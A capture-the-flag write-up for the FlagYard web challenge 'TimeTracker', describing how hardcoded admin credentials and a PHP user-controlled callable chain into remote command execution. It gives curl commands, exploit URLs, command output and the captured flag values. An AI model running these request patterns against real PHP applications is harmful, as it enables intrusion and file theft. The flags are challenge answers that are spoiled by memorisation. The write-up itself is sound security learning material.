# TimeTracker (TimeTracker Pro)

## Category
Web (FlagYard, easy, 140 pts) — PHP

## Summary
TimeTracker Pro ships its own source (`TimeTracker.zip`: `config.php`, `index.php`,
`logout.php`). Two flaws chain into RCE:

1. **Hardcoded credentials** — `index.php:9`:
   `if ($_POST['username'] === 'admin' && $_POST['password'] === 'admin123')` → log in as the admin.
2. **User-controlled callable** — the "Data Processing Tools" action validates three processor
   names and then falls through to a dynamic call with an attacker-supplied function name
   (`index.php:154-167`):
   ```php
   $processor = $_GET['processor'];
   $data      = $_GET['data'];
   if     ($processor === 'calculate_overtime') { ... }
   elseif ($processor === 'format_currency')    { ... }
   elseif ($processor === 'validate_hours')     { ... }
   else { $processor($data); }        // <-- arbitrary function call
   ```
   `GET /index.php?action=process_data&processor=system&data=<cmd>` executes shell commands.
   The flag is a per-instance file at `/app/flag.txt`.

**Flag (this instance): `FlagY{1f720e08e4f184c7b3d5e1faa83ba956}`** — the public writeup's
`FlagY{76547d812a5d0be7a305e917aa600868}` is a different instance.

## Steps
1. Read the shipped sources (see `tt_local/`, extracted from the provided `TimeTracker.zip`).
   Credentials `admin` / `admin123` are a literal comparison in `index.php`.
2. `POST /index.php` with `username=admin&password=admin123` — keep the returned `PHPSESSID`.
3. Hit the sink: `GET /index.php?action=process_data&processor=system&data=id`.
   Command output is printed *before* the page chrome (`system` writes to stdout directly).
4. Read the flag: `...&processor=system&data=cat%20/app/flag.txt` → `/app/flag.txt`
   (40 B, `nobody:nogroup`, written at container start).

## Verification
RCE proven with ordinary system output, and the flag re-read **five** independent ways:

| read | `processor` / `data` | result |
|---|---|---|
| 1 | `system` / `cat /app/flag.txt` | `FlagY{1f720e08e4f184c7b3d5e1faa83ba956}` |
| 2 | `passthru` / `cat /app/flag.txt` | same |
| 3 | `readfile` / `/app/flag.txt` | same (**no shell needed** — prints the file) |
| 4 | `highlight_file` / `/app/flag.txt` | same |
| 5 | `system` / `ls -la /app` | `flag.txt  (40 B, nobody nogroup)`, `run`, `web/` |

Proof the callable really executes: `id` → `uid=1000 gid=1000 groups=1000`;
`uname -a` → `Linux app 5.10.134-18.0.1.lifsea8.x86_64 #1 SMP Tue Jan 14 11:16:44 CST 2025 x86_64 GNU/Linux`.

Useful nuance when the sink is `$fn($arg)` (return value **discarded**): pick functions that
*print* (`system`, `passthru`, `readfile`, `highlight_file`, `printf`) — `file_get_contents`
returned nothing here precisely because its return value is thrown away, while `readfile` on the
same path printed the flag.

## Reproduce
```bash
cd FLAG_YARD/TimeTracker
python3 solve_timetracker_local.py http://k9604aecf05c10236c77fa7a2ed5271ec.playat.flagyard.com
python3 verify_timetracker.py     http://<host>       # RCE proof + 5 independent flag reads
# manual:
curl -s -c j.txt -d 'username=admin&password=admin123' http://<host>/index.php -o /dev/null
curl -s -b j.txt 'http://<host>/index.php?action=process_data&processor=system&data=id'
curl -s -b j.txt 'http://<host>/index.php?action=process_data&processor=readfile&data=/app/flag.txt'
```

Public references kept in `extracted/`: `sagar_exploit.py` (Sagar Ali's `system`-based PoC),
`fares_solve_timetracker.py` + `fares_TimeTracker_Writeup.md` (hardcoded-creds path), and the
official mirror's copy of the sources under `extracted/official_*.php`.

> Note: the mirror's build is *not* byte-identical to the shipped one
> (`official_index.php` 17288 B vs `tt_local/index.php` 17664 B). Always analyse the artifact
> that came with the challenge, and re-confirm the sink live.

## Techniques
`HardcodedCredentialsSourceDisclosure` · `UserControlledCallableRce` (PHP variable function
`$processor($data)`) · `ShellFreeFileReadViaCallable` (`readfile`/`highlight_file`).

## Flag
FlagY{1f720e08e4f184c7b3d5e1faa83ba956}
